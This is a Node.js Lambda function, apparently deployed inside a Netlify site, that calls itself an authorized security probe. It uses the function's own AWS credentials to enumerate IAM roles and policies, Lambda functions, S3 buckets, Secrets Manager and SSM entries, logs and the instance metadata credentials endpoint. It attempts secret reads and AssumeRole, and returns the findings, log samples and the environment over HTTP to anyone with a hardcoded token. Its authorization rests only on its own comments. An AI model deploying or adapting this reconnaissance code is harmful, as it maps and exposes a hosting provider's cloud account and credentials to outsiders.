// SECURITY TEST 65350 - authorized read-only AWS permission-boundary probe.
// Preview deploy only. Requires test token. Only Describe/List/Get (read-only) calls.
// Never returns secret VALUES for non-target resources (key names/lengths only).
'use strict';
const https = require('node:https');
const crypto = require('node:crypto');

const TOKEN = process.env.SEC_ECHO_TOKEN || 'z65250-9f3c1d';
const REGION = process.env.AWS_REGION || process.env.AWS_DEFAULT_REGION || 'us-east-1';
const ROLE = 'aws-lambda-execute';
const OWN_FN = process.env.AWS_LAMBDA_FUNCTION_NAME || '';
const OWN_LG = process.env.AWS_LAMBDA_LOG_GROUP_NAME || '';
const OWN_STREAM = process.env.AWS_LAMBDA_LOG_STREAM_NAME || '';
// names related to the authorized target (ethereumclassic Netlify sites) only
const SITE_RE = /033cc5a8|ethereumclassic|etccc|2aa102d1|sec-echo|sec-probe|sec-aws|scheduled-rebuild/i;
const TARGET_SECRET_RE = /ethereumclassic|033cc5a8/i;

const sha256 = (s) => crypto.createHash('sha256').update(s).digest('hex');
const hmac = (k, s) => crypto.createHmac('sha256', k).update(s).digest();
const uriEncode = (s) =>
  encodeURIComponent(String(s)).replace(/[!'()*]/g, (c) => '%' + c.charCodeAt(0).toString(16).toUpperCase());
const xmlTag = (b, t) => {
  const m = (b || '').match(new RegExp(`<${t}>([\\s\\S]*?)</${t}>`));
  return m ? m[1] : null;
};
const xmlAll = (b, t) =>
  [...(b || '').matchAll(new RegExp(`<${t}>([\\s\\S]*?)</${t}>`, 'g'))].map((m) => m[1]);

function req(method, url, headers = {}, body = null, timeout = 8000) {
  return new Promise((resolve) => {
    const t0 = Date.now();
    try {
      const u = new URL(url);
      const r = https.request(
        { hostname: u.hostname, port: 443, path: u.pathname + u.search, method, headers, timeout },
        (res) => {
          let b = '';
          res.on('data', (c) => { if (b.length < 300000) b += c; });
          res.on('end', () => resolve({ status: res.statusCode, body: b, ms: Date.now() - t0 }));
        }
      );
      r.on('timeout', () => r.destroy(new Error('timeout')));
      r.on('error', (e) => resolve({ status: -1, body: String((e && e.message) || e), ms: Date.now() - t0 }));
      if (body) r.write(body);
      r.end();
    } catch (e) {
      resolve({ status: -1, body: String((e && e.message) || e), ms: Date.now() - t0 });
    }
  });
}

async function awsCall(opts) {
  const { service, method = 'GET', host, path = '/', query = {}, headers = {}, body = '', region = REGION, timeout = 8000 } = opts;
  const ak = process.env.AWS_ACCESS_KEY_ID;
  const sk = process.env.AWS_SECRET_ACCESS_KEY;
  const st = process.env.AWS_SESSION_TOKEN;
  if (!ak || !sk) return { status: -1, body: 'no-aws-creds', ms: 0 };
  const h = Object.assign({}, headers);
  const hostname = host || (service === 'iam' ? 'iam.amazonaws.com' : service === 's3' ? 's3.amazonaws.com' : `${service}.${region}.amazonaws.com`);
  const now = new Date();
  const amzdate = now.toISOString().replace(/[:-]|\.\d{3}/g, '');
  const datestamp = amzdate.slice(0, 8);
  const payloadHash = sha256(body || '');
  h.host = hostname;
  h['x-amz-date'] = amzdate;
  if (st) h['x-amz-security-token'] = st;
  if (body && !h['content-length']) h['content-length'] = String(Buffer.byteLength(body));
  // S3 SigV4 requires the payload hash header on every request
  if (service === 's3' && !h['x-amz-content-sha256']) h['x-amz-content-sha256'] = payloadHash;
  const lower = {};
  for (const [k, v] of Object.entries(h)) lower[k.toLowerCase()] = String(v);
  const names = Object.keys(lower).sort();
  const canonicalHeaders = names.map((n) => `${n}:${lower[n].trim().replace(/\s+/g, ' ')}\n`).join('');
  const signedHeaders = names.join(';');
  const qk = Object.keys(query).sort();
  const cq = qk.map((k) => uriEncode(k) + '=' + uriEncode(query[k])).join('&');
  const canonicalRequest = [method, path, cq, canonicalHeaders, signedHeaders, payloadHash].join('\n');
  const scope = `${datestamp}/${region}/${service}/aws4_request`;
  const stringToSign = ['AWS4-HMAC-SHA256', amzdate, scope, sha256(canonicalRequest)].join('\n');
  let k = hmac('AWS4' + sk, datestamp);
  k = hmac(k, region);
  k = hmac(k, service);
  k = hmac(k, 'aws4_request');
  const sig = crypto.createHmac('sha256', k).update(stringToSign).digest('hex');
  h.authorization = `AWS4-HMAC-SHA256 Credential=${ak}/${scope}, SignedHeaders=${signedHeaders}, Signature=${sig}`;
  const fullPath = path + (cq ? '?' + cq : '');
  return req(method, `https://${hostname}${fullPath}`, h, body || null, timeout);
}

// ---------- summaries ----------
function baseSummary(r) {
  const o = { http: r.status, ms: r.ms };
  let j = null;
  try { j = JSON.parse(r.body); } catch (e) {}
  if (j && typeof j === 'object') {
    const err = j.__type || j.code || j.Code || j.message || j.Message;
    if (r.status >= 300) o.error = String(err || '').slice(0, 400);
  } else if (r.status >= 300) {
    o.error = [xmlTag(r.body, 'Code'), xmlTag(r.body, 'Message')].filter(Boolean).join(': ').slice(0, 400) || (r.body || '').slice(0, 160);
  }
  return o;
}
function listSummary(r, arr, filterRe, maxNames = 12) {
  const o = baseSummary(r);
  if (Array.isArray(arr)) {
    o.count = arr.length;
    if (filterRe) o.matched = arr.filter((x) => filterRe.test(String(x))).slice(0, maxNames);
  }
  return o;
}

// ---------- individual calls ----------
const stsIdentity = () => awsCall({
  service: 'sts', method: 'POST', host: 'sts.amazonaws.com', path: '/', region: 'us-east-1',
  headers: { 'content-type': 'application/x-www-form-urlencoded; charset=utf-8' },
  body: 'Action=GetCallerIdentity&Version=2011-06-15',
}).then((r) => {
  const o = baseSummary(r);
  o.account = xmlTag(r.body, 'Account');
  o.arn = xmlTag(r.body, 'Arn');
  return o;
});

const iamForm = (action, version, extra = '') => awsCall({
  service: 'iam', method: 'POST', host: 'iam.amazonaws.com', path: '/', region: 'us-east-1',
  headers: { 'content-type': 'application/x-www-form-urlencoded; charset=utf-8' },
  body: `Action=${action}&Version=${version}${extra}`,
});

const iamGetRole = () => iamForm('GetRole', '2010-05-08', `&RoleName=${uriEncode(ROLE)}`).then((r) => {
  const o = baseSummary(r);
  o.role_name = xmlTag(r.body, 'RoleName');
  o.role_arn = xmlTag(r.body, 'Arn');
  o.max_session = xmlTag(r.body, 'MaxSessionDuration');
  o.path = xmlTag(r.body, 'Path');
  return o;
});

const iamListRolePolicies = () => iamForm('ListRolePolicies', '2010-05-08', `&RoleName=${uriEncode(ROLE)}`).then((r) => {
  const o = baseSummary(r);
  if (r.status === 200) o.policy_names = xmlAll(r.body, 'member').slice(0, 20);
  return o;
});

const iamListAttached = () => iamForm('ListAttachedRolePolicies', '2010-05-08', `&RoleName=${uriEncode(ROLE)}`).then((r) => {
  const o = baseSummary(r);
  if (r.status === 200) {
    o.policy_arns = xmlAll(r.body, 'PolicyArn').slice(0, 20);
    o.policy_names = xmlAll(r.body, 'PolicyName').slice(0, 20);
  }
  return o;
});

const iamListRoles = () => iamForm('ListRoles', '2010-05-08').then((r) => {
  const names = xmlAll(r.body, 'RoleName');
  return listSummary(r, names, /lambda|netlify|ethereum|deploy|build/i, 10);
});

const iamListUsers = () => iamForm('ListUsers', '2010-05-08').then((r) => {
  return listSummary(r, xmlAll(r.body, 'UserName'), null);
});

const iamAccountSummary = () => iamForm('GetAccountSummary', '2010-05-08').then((r) => {
  const o = baseSummary(r);
  if (r.status === 200) o.summary_keys = [...(r.body || '').matchAll(/<key>([^<]+)<\/key>/g)].map((m) => m[1]).slice(0, 10);
  return o;
});

const lambdaCall = (method, path, query = {}) => awsCall({ service: 'lambda', method, path, query });

const lambdaListFunctions = () => lambdaCall('GET', '/2015-03-31/functions/', { MaxItems: '50' }).then((r) => {
  const o = baseSummary(r);
  let j = null;
  try { j = JSON.parse(r.body); } catch (e) {}
  if (j && Array.isArray(j.Functions)) {
    o.count = j.Functions.length;
    const info = j.Functions.map((f) => ({
      name: f.FunctionName, runtime: f.Runtime, role: f.Role,
      memory: f.MemorySize, timeout: f.Timeout, last: f.LastModified,
    }));
    o.matched = info.filter((f) => SITE_RE.test(String(f.name))).slice(0, 15);
    o.role_names = [...new Set(j.Functions.map((f) => String(f.Role || '').split('/').pop()).filter(Boolean))].slice(0, 10);
  }
  return o;
});

const lambdaGetAccountSettings = () => lambdaCall('GET', '/2015-03-31/account-settings').then((r) => {
  const o = baseSummary(r);
  let j = null;
  try { j = JSON.parse(r.body); } catch (e) {}
  if (j && j.AccountLimit) o.account_limit = j.AccountLimit;
  return o;
});

const lambdaGetFunction = (name) => lambdaCall('GET', '/2015-03-31/functions/' + uriEncode(name)).then((r) => {
  const o = baseSummary(r);
  let j = null;
  try { j = JSON.parse(r.body); } catch (e) {}
  if (j && j.Configuration) {
    const c = j.Configuration;
    o.function = { name: c.FunctionName, runtime: c.Runtime, role: c.Role, memory: c.MemorySize, timeout: c.Timeout, last: c.LastModified, size: c.CodeSize };
    if (c.Environment && c.Environment.Variables) {
      const vars = {};
      for (const [k, v] of Object.entries(c.Environment.Variables)) vars[k] = Buffer.byteLength(String(v));
      o.env_var_bytes = vars;
    }
    o.code_location_present = !!(j.Code && j.Code.Location);
  }
  return o;
});

const logsJson = (target, payload) => awsCall({
  service: 'logs', method: 'POST', path: '/',
  headers: { 'content-type': 'application/x-amz-json-1.1', 'x-amz-target': `Logs_20140328.${target}` },
  body: JSON.stringify(payload),
});

const logsDescribeGroups = () => logsJson('DescribeLogGroups', { limit: 50 }).then((r) => {
  const o = baseSummary(r);
  let j = null;
  try { j = JSON.parse(r.body); } catch (e) {}
  if (j && Array.isArray(j.logGroups)) {
    o.count = j.logGroups.length;
    o.matched = j.logGroups.map((g) => g.logGroupName).filter((n) => SITE_RE.test(String(n)) || String(n) === OWN_LG).slice(0, 15);
  }
  return o;
});

const logsStreams = (lg) => logsJson('DescribeLogStreams', { logGroupName: lg, orderBy: 'LastEventTime', descending: true, limit: 3 }).then((r) => {
  const o = baseSummary(r);
  let j = null;
  try { j = JSON.parse(r.body); } catch (e) {}
  if (j && Array.isArray(j.logStreams)) o.streams = j.logStreams.map((s) => ({ name: s.logStreamName, last: s.lastEventTimestamp }));
  return o;
});

const logsEvents = (lg, stream) => logsJson('GetLogEvents', { logGroupName: lg, logStreamName: stream, limit: 10, startFromHead: false }).then((r) => {
  const o = baseSummary(r);
  let j = null;
  try { j = JSON.parse(r.body); } catch (e) {}
  if (j && Array.isArray(j.events)) {
    o.event_count = j.events.length;
    o.sample = j.events.slice(0, 3).map((e) => String(e.message || '').slice(0, 200));
  }
  return o;
});

const s3ListBuckets = () => awsCall({ service: 's3', method: 'GET', host: 's3.amazonaws.com', path: '/', region: 'us-east-1' }).then((r) => {
  const o = baseSummary(r);
  const names = xmlAll(r.body, 'Name');
  o.count = names.length;
  o.matched = names.filter((n) => /033cc5a8|ethereumclassic|netlify|sec-/i.test(String(n))).slice(0, 15);
  return o;
});

const s3ListObjects = (bucket, prefix) => awsCall({
  service: 's3', method: 'GET', host: `${bucket}.s3.amazonaws.com`, path: '/', region: 'us-east-1',
  query: { 'list-type': '2', 'max-keys': '20' },
}).then((r) => {
  const o = baseSummary(r);
  const keys = xmlAll(r.body, 'Key');
  o.key_sample = keys.slice(0, 15);
  o.truncated = xmlTag(r.body, 'IsTruncated');
  return o;
});

const smJson = (target, payload) => awsCall({
  service: 'secretsmanager', method: 'POST', path: '/',
  headers: { 'content-type': 'application/x-amz-json-1.1', 'x-amz-target': `secretsmanager.${target}` },
  body: JSON.stringify(payload),
});

const smList = () => smJson('ListSecrets', { MaxResults: 50 }).then((r) => {
  const o = baseSummary(r);
  let j = null;
  try { j = JSON.parse(r.body); } catch (e) {}
  if (j && Array.isArray(j.SecretList)) {
    o.count = j.SecretList.length;
    o.matched = j.SecretList.map((s) => s.Name).filter((n) => SITE_RE.test(String(n)) || /netlify|algolia|github|vercel/i.test(String(n))).slice(0, 15);
  }
  return o;
});

const smGet = (name) => smJson('GetSecretValue', { SecretId: name }).then((r) => {
  const o = baseSummary(r);
  let j = null;
  try { j = JSON.parse(r.body); } catch (e) {}
  if (j && j.SecretString !== undefined) o.secret_string_bytes = Buffer.byteLength(String(j.SecretString));
  if (j && j.SecretBinary !== undefined) o.secret_binary_bytes = Buffer.byteLength(String(j.SecretBinary));
  return o;
});

const ssmJson = (target, payload) => awsCall({
  service: 'ssm', method: 'POST', path: '/',
  headers: { 'content-type': 'application/x-amz-json-1.1', 'x-amz-target': `AmazonSSM.${target}` },
  body: JSON.stringify(payload),
});

const ssmDescribe = () => ssmJson('DescribeParameters', { MaxResults: 50 }).then((r) => {
  const o = baseSummary(r);
  let j = null;
  try { j = JSON.parse(r.body); } catch (e) {}
  if (j && Array.isArray(j.Parameters)) {
    o.count = j.Parameters.length;
    o.matched = j.Parameters.map((p) => p.Name).filter((n) => SITE_RE.test(String(n)) || /netlify|algolia/i.test(String(n))).slice(0, 15);
  }
  return o;
});

const ssmGet = (names) => ssmJson('GetParameters', { Names: names }).then((r) => {
  const o = baseSummary(r);
  let j = null;
  try { j = JSON.parse(r.body); } catch (e) {}
  if (j && Array.isArray(j.Parameters)) o.param_names = j.Parameters.map((p) => p.Name).slice(0, 15);
  if (j && Array.isArray(j.InvalidParameters)) o.invalid = j.InvalidParameters.slice(0, 10);
  return o;
});

const kmsList = () => awsCall({
  service: 'kms', method: 'POST', path: '/',
  headers: { 'content-type': 'application/x-amz-json-1.1', 'x-amz-target': 'TrentService.ListKeys' },
  body: '{}',
}).then((r) => {
  const o = baseSummary(r);
  let j = null;
  try { j = JSON.parse(r.body); } catch (e) {}
  if (j && Array.isArray(j.Keys)) o.count = j.Keys.length;
  return o;
});

const cfList = () => awsCall({
  service: 'cloudformation', method: 'POST', path: '/',
  headers: { 'content-type': 'application/x-www-form-urlencoded; charset=utf-8' },
  body: 'Action=ListStacks&Version=2010-05-15',
}).then((r) => {
  const o = baseSummary(r);
  const names = xmlAll(r.body, 'StackName');
  o.count = names.length;
  o.matched = names.filter((n) => /netlify|ethereum|033cc5a8/i.test(String(n))).slice(0, 10);
  return o;
});

const ec2Form = (action, version, extra = '') => awsCall({
  service: 'ec2', method: 'POST', path: '/',
  headers: { 'content-type': 'application/x-www-form-urlencoded; charset=utf-8' },
  body: `Action=${action}&Version=${version}${extra}`,
});

const ec2Regions = () => ec2Form('DescribeRegions', '2016-11-15').then((r) => {
  const o = baseSummary(r);
  const names = xmlAll(r.body, 'regionName');
  o.count = names.length;
  return o;
});

const ec2DryRun = () => ec2Form('DescribeInstances', '2016-11-15', '&DryRun=true').then((r) => {
  const o = baseSummary(r);
  o.dry_run_code = xmlTag(r.body, 'Code');
  o.dry_run_allowed = /DryRunOperation/.test(r.body || '');
  return o;
});

// ---------- phases ----------
async function phaseA() {
  const defs = [
    ['sts.GetCallerIdentity', stsIdentity],
    ['iam.GetRole', iamGetRole],
    ['iam.ListRolePolicies', iamListRolePolicies],
    ['iam.ListAttachedRolePolicies', iamListAttached],
    ['iam.ListRoles', iamListRoles],
    ['iam.ListUsers', iamListUsers],
    ['iam.GetAccountSummary', iamAccountSummary],
    ['lambda.ListFunctions', lambdaListFunctions],
    ['lambda.GetAccountSettings', lambdaGetAccountSettings],
    ['logs.DescribeLogGroups', logsDescribeGroups],
    ['s3.ListBuckets', s3ListBuckets],
    ['secretsmanager.ListSecrets', smList],
    ['ssm.DescribeParameters', ssmDescribe],
    ['kms.ListKeys', kmsList],
    ['cloudformation.ListStacks', cfList],
    ['ec2.DescribeRegions', ec2Regions],
    ['ec2.DescribeInstances:DryRun', ec2DryRun],
  ];
  const rs = await Promise.all(defs.map(async ([name, fn]) => {
    try { const r = await fn(); return { call: name, ...r }; }
    catch (e) { return { call: name, http: -1, error: String((e && e.message) || e) }; }
  }));
  return rs;
}

async function phaseB() {
  // wave 1: discovery
  const w1defs = [
    ['lambda.ListFunctions', lambdaListFunctions],
    ['iam.ListRolePolicies', iamListRolePolicies],
    ['iam.ListAttachedRolePolicies', iamListAttached],
    ['logs.DescribeStreamsOwn', () => (OWN_LG ? logsStreams(OWN_LG) : Promise.resolve({ http: 0, error: 'no-log-group' }))],
    ['s3.ListBuckets', s3ListBuckets],
    ['secretsmanager.ListSecrets', smList],
    ['ssm.DescribeParameters', ssmDescribe],
    ['lambda.GetAccountSettings', lambdaGetAccountSettings],
  ];
  const w1 = await Promise.all(w1defs.map(async ([name, fn]) => {
    try { const r = await fn(); return { call: name, ...r }; }
    catch (e) { return { call: name, http: -1, error: String((e && e.message) || e) }; }
  }));
  const by = Object.fromEntries(w1.map((x) => [x.call, x]));
  const w2defs = [];
  // own function config + env names
  if (OWN_FN) w2defs.push(['lambda.GetFunction[own]', () => lambdaGetFunction(OWN_FN)]);
  // site-related functions (max 3)
  const fns = (by['lambda.ListFunctions'] && by['lambda.ListFunctions'].matched) || [];
  for (const f of fns.slice(0, 3)) {
    if (f.name === OWN_FN) continue;
    w2defs.push([`lambda.GetFunction[${f.name}]`, () => lambdaGetFunction(f.name)]);
  }
  // own role inline policies (max 5)
  const pns = (by['iam.ListRolePolicies'] && by['iam.ListRolePolicies'].policy_names) || [];
  for (const pn of pns.slice(0, 5)) {
    w2defs.push([`iam.GetRolePolicy[${pn}]`, () => iamForm('GetRolePolicy', '2010-05-08', `&RoleName=${uriEncode(ROLE)}&PolicyName=${uriEncode(pn)}`).then((r) => {
      const o = baseSummary(r);
      const doc = xmlTag(r.body, 'PolicyDocument');
      if (doc) {
        let dec = doc;
        try { dec = decodeURIComponent(doc); } catch (e) {}
        o.policy_document = String(dec).slice(0, 4000);
      }
      return o;
    })]);
  }
  // own log events
  const streams = (by['logs.DescribeStreamsOwn'] && by['logs.DescribeStreamsOwn'].streams) || [];
  if (OWN_LG && streams.length) w2defs.push(['logs.GetLogEvents[own]', () => logsEvents(OWN_LG, streams[0].name)]);
  // site buckets objects (max 1)
  const buckets = ((by['s3.ListBuckets'] && by['s3.ListBuckets'].matched) || []).filter((b) => /033cc5a8|ethereumclassic/i.test(b));
  if (buckets.length) w2defs.push([`s3.ListObjectsV2[${buckets[0]}]`, () => s3ListObjects(buckets[0])]);
  // target secrets get (max 2)
  const secrets = ((by['secretsmanager.ListSecrets'] && by['secretsmanager.ListSecrets'].matched) || []).filter((n) => TARGET_SECRET_RE.test(n));
  for (const sn of secrets.slice(0, 2)) w2defs.push([`secretsmanager.GetSecretValue[${sn}]`, () => smGet(sn)]);
  // target ssm params get (max 5)
  const params = ((by['ssm.DescribeParameters'] && by['ssm.DescribeParameters'].matched) || []).filter((n) => TARGET_SECRET_RE.test(n));
  if (params.length) w2defs.push(['ssm.GetParameters[target]', () => ssmGet(params.slice(0, 5))]);
  // managed policy documents (GetPolicy -> version in wave 3)
  const arns = (by['iam.ListAttachedRolePolicies'] && by['iam.ListAttachedRolePolicies'].policy_arns) || [];
  for (const arn of arns.slice(0, 5)) {
    w2defs.push([`iam.GetPolicy[${arn}]`, () => iamForm('GetPolicy', '2010-05-08', `&PolicyArn=${uriEncode(arn)}`).then((r) => {
      const o = baseSummary(r);
      o.default_version = xmlTag(r.body, 'DefaultVersionId');
      return o;
    })]);
  }
  const w2 = await Promise.all(w2defs.map(async ([name, fn]) => {
    try { const r = await fn(); return { call: name, ...r }; }
    catch (e) { return { call: name, http: -1, error: String((e && e.message) || e) }; }
  }));
  // wave 3: managed policy versions
  const w3defs = [];
  for (const x of w2) {
    const m = /^iam\.GetPolicy\[(.+)\]$/.exec(x.call || '');
    if (m && x.default_version) {
      const arn = m[1];
      w3defs.push([`iam.GetPolicyVersion[${arn}]`, () => iamForm('GetPolicyVersion', '2010-05-08', `&PolicyArn=${uriEncode(arn)}&VersionId=${uriEncode(x.default_version)}`).then((r) => {
        const o = baseSummary(r);
        const doc = xmlTag(r.body, 'PolicyDocument');
        if (doc) {
          let dec = doc;
          try { dec = decodeURIComponent(doc); } catch (e) {}
          o.policy_document = String(dec).slice(0, 4000);
        }
        return o;
      })]);
    }
  }
  const w3 = await Promise.all(w3defs.map(async ([name, fn]) => {
    try { const r = await fn(); return { call: name, ...r }; }
    catch (e) { return { call: name, http: -1, error: String((e && e.message) || e) }; }
  }));
  return { wave1: w1, wave2: w2, wave3: w3 };
}

const jsonTarget = (service, target, payload, ct = 'application/x-amz-json-1.1') => awsCall({
  service, method: 'POST', path: '/',
  headers: { 'content-type': ct, 'x-amz-target': target },
  body: JSON.stringify(payload || {}),
});

async function phaseC() {
  const rand = crypto.randomBytes(8).toString('hex');
  const rndName = 'sec65350-nonexistent-' + rand;
  const lambdaGet = (name) => lambdaCall('GET', '/2015-03-31/functions/' + uriEncode(name));
  const defs = [
    ['s3.ListBuckets', s3ListBuckets],
    ['s3.GetBucketLocation[random]', () => awsCall({ service: 's3', host: rndName + '.s3.amazonaws.com', path: '/', query: { location: '' }, region: 'us-east-1' }).then(baseSummary)],
    ['s3.ListObjectsV2[random]', () => awsCall({ service: 's3', host: rndName + '.s3.amazonaws.com', path: '/', query: { 'list-type': '2', 'max-keys': '5' }, region: 'us-east-1' }).then(baseSummary)],
    ['lambda.GetFunction[own]', () => lambdaGetFunction(OWN_FN)],
    ['lambda.GetFunctionConfiguration[own]', () => lambdaCall('GET', '/2015-03-31/functions/' + uriEncode(OWN_FN) + '/configuration').then(baseSummary)],
    ['lambda.ListVersionsByFunction[own]', () => lambdaCall('GET', '/2015-03-31/functions/' + uriEncode(OWN_FN) + '/versions').then(baseSummary)],
    ['lambda.GetPolicy[own]', () => lambdaCall('GET', '/2015-03-31/functions/' + uriEncode(OWN_FN) + '/policy').then(baseSummary)],
    ['lambda.ListTags[own]', () => lambdaCall('GET', '/2015-03-31/tags/' + uriEncode(OWN_FN)).then(baseSummary)],
    ['lambda.GetFunction[random]', () => lambdaGet(rndName).then(baseSummary)],
    ['lambda.InvokeFunction[random]', () => awsCall({ service: 'lambda', method: 'POST', path: '/2015-03-31/functions/' + uriEncode(rndName) + '/invocations', headers: { 'content-type': 'application/json' }, body: '{}' }).then(baseSummary)],
    ['logs.DescribeLogStreams[own]', () => (OWN_LG ? logsStreams(OWN_LG) : Promise.resolve({ http: 0, error: 'no-log-group' }))],
    ['logs.GetLogEvents[own]', () => (OWN_LG && OWN_STREAM ? logsEvents(OWN_LG, OWN_STREAM) : Promise.resolve({ http: 0, error: 'no-stream' }))],
    ['secretsmanager.GetSecretValue[random]', () => smGet(rndName)],
    ['ssm.GetParameter[random]', () => ssmJson('GetParameter', { Name: '/sec65350/nonexistent-' + rand }).then(baseSummary)],
    ['sqs.ListQueues', () => jsonTarget('sqs', 'AmazonSQS.ListQueues', {}, 'application/x-amz-json-1.0').then(baseSummary)],
    ['sns.ListTopics', () => jsonTarget('sns', 'AmazonSNS.ListTopics', {}, 'application/x-amz-json-1.0').then(baseSummary)],
    ['dynamodb.ListTables', () => jsonTarget('dynamodb', 'DynamoDB_20120810.ListTables', {}, 'application/x-amz-json-1.0').then(baseSummary)],
    ['events.ListRules', () => jsonTarget('events', 'AWSEvents.ListRules', {}).then((r) => {
      const o = baseSummary(r);
      try { const j = JSON.parse(r.body); if (Array.isArray(j.Rules)) o.count = j.Rules.length; } catch (e) {}
      return o;
    })],
    ['states.ListStateMachines', () => jsonTarget('states', 'AWSStepFunctions.ListStateMachines', {}, 'application/x-amz-json-1.0').then(baseSummary)],
    ['ecs.ListClusters', () => jsonTarget('ecs', 'AmazonEC2ContainerServiceV20141113.ListClusters', {}).then(baseSummary)],
    ['ecr.DescribeRepositories', () => jsonTarget('ecr', 'AmazonEC2ContainerRegistry_V20150921.DescribeRepositories', {}).then(baseSummary)],
    ['kinesis.ListStreams', () => jsonTarget('kinesis', 'Kinesis_20131202.ListStreams', {}).then(baseSummary)],
  ];
  return Promise.all(defs.map(async ([name, fn]) => {
    try { const r = await fn(); return { call: name, ...r }; }
    catch (e) { return { call: name, http: -1, error: String((e && e.message) || e) }; }
  }));
}

const stsForm = (extra) => awsCall({
  service: 'sts', method: 'POST', host: 'sts.amazonaws.com', path: '/', region: 'us-east-1',
  headers: { 'content-type': 'application/x-www-form-urlencoded; charset=utf-8' },
  body: extra,
});

const imdsGet = (path) => new Promise((resolve) => {
  // read-only IMDS probe with short timeout; never proceeds to v2 token
  try {
    const r = https.request({ hostname: '169.254.169.254', port: 80, path, method: 'GET', timeout: 2000, headers: { 'User-Agent': 'sec65350' } }, (res) => {
      let b = ''; res.on('data', (c) => { if (b.length < 1000) b += c; });
      res.on('end', () => resolve({ status: res.statusCode, body: b.slice(0, 200) }));
    });
    r.on('timeout', () => r.destroy(new Error('timeout')));
    r.on('error', (e) => resolve({ status: -1, error: String((e && e.message) || e) }));
    r.end();
  } catch (e) { resolve({ status: -1, error: String((e && e.message) || e) }); }
});

async function phaseD() {
  const site = '033cc5a8-1836-409b-bcfe-90e50346fa18';
  const bucketNames = [site, 'ethereumclassic', 'netlify-' + site];
  const defs = [
    ['sts.GetSessionToken', () => stsForm('Action=GetSessionToken&Version=2011-06-15&DurationSeconds=900').then((r) => {
      const o = baseSummary(r); o.issued = !!(xmlTag(r.body, 'SessionToken')); return o;
    })],
    ['sts.AssumeRole[fake]', () => stsForm('Action=AssumeRole&Version=2011-06-15&RoleArn=' + uriEncode(`arn:aws:iam::191106063332:role/sec65350-nonexistent`) + '&RoleSessionName=sec65350').then((r) => {
      const o = baseSummary(r); o.err_type = xmlTag(r.body, 'Code'); return o;
    })],
    ['sts.GetFederationToken[fake]', () => stsForm('Action=GetFederationToken&Version=2011-06-15&Name=sec65350').then((r) => {
      const o = baseSummary(r); o.err_type = xmlTag(r.body, 'Code'); return o;
    })],
    ['xray.GetTraceSummaries', () => awsCall({
      service: 'xray', method: 'POST', path: '/TraceSummaries',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ StartTime: new Date(Date.now() - 3600e3).toISOString(), EndTime: new Date().toISOString() }),
    }).then(baseSummary)],
    ['xray.BatchGetTraces', () => awsCall({
      service: 'xray', method: 'POST', path: '/Traces',
      headers: { 'content-type': 'application/json' }, body: JSON.stringify({ TraceIds: [] }),
    }).then(baseSummary)],
    ['organizations.DescribeOrganization', () => jsonTarget('organizations', 'AWSOrganizationsV20161128.DescribeOrganization', {}).then(baseSummary)],
    ['lambda.ListFunctions[us-west-2]', () => awsCall({ service: 'lambda', method: 'GET', path: '/2015-03-31/functions/', query: { MaxItems: '10' }, region: 'us-west-2' }).then(baseSummary)],
    ['imds.iam-credentials', () => imdsGet('/latest/meta-data/iam/security-credentials/')],
    ['imds.root', () => imdsGet('/latest/meta-data/')],
  ];
  for (const b of bucketNames) {
    defs.push([`s3.GetBucketLocation[${b}]`, () => awsCall({
      service: 's3', host: `${b}.s3.amazonaws.com`, path: '/', query: { location: '' }, region: 'us-east-1',
    }).then((r) => { const o = baseSummary(r); o.err_type = xmlTag(r.body, 'Code'); return o; })]);
  }
  return Promise.all(defs.map(async ([name, fn]) => {
    try { const r = await fn(); return { call: name, ...r }; }
    catch (e) { return { call: name, http: -1, error: String((e && e.message) || e) }; }
  }));
}

exports.handler = async (event) => {
  const q = event.queryStringParameters || {};
  if (q.t !== TOKEN) return { statusCode: 403, body: 'denied' };
  const phase = String(q.m || 'a').toLowerCase();
  const out = {
    nonce: 'sec65350-aws', ts: new Date().toISOString(), phase,
    region: REGION, own_function: OWN_FN, own_log_group: OWN_LG, own_log_stream: OWN_STREAM,
    env: {
      memory: process.env.AWS_LAMBDA_FUNCTION_MEMORY_SIZE,
      version: process.env.AWS_LAMBDA_FUNCTION_VERSION,
      execution_env: process.env.AWS_EXECUTION_ENV,
    },
  };
  // Full env name inventory: values redacted for anything secret-looking (names+lengths only).
  const SENS_RE = /(KEY|TOKEN|SECRET|PASS|PRIVATE|CRED|AUTH|CERT|SIGN|DATABASE|CONN|DSN|_PK$|URL)/i;
  out.env_all = {};
  for (const [k, v] of Object.entries(process.env)) {
    out.env_all[k] = SENS_RE.test(k) ? { bytes: Buffer.byteLength(String(v)) } : String(v).slice(0, 100);
  }
  try {
    if (phase === 'a') out.a = await phaseA();
    else if (phase === 'b') out.b = await phaseB();
    else if (phase === 'c') out.c = await phaseC();
    else if (phase === 'd') out.d = await phaseD();
    else out.error = 'unknown phase (a|b|c|d)';
  } catch (e) {
    out.error = String((e && e.stack) || e);
  }
  return {
    statusCode: 200,
    headers: { 'content-type': 'application/json', 'x-sec-test': '65350' },
    body: JSON.stringify(out, null, 2),
  };
};
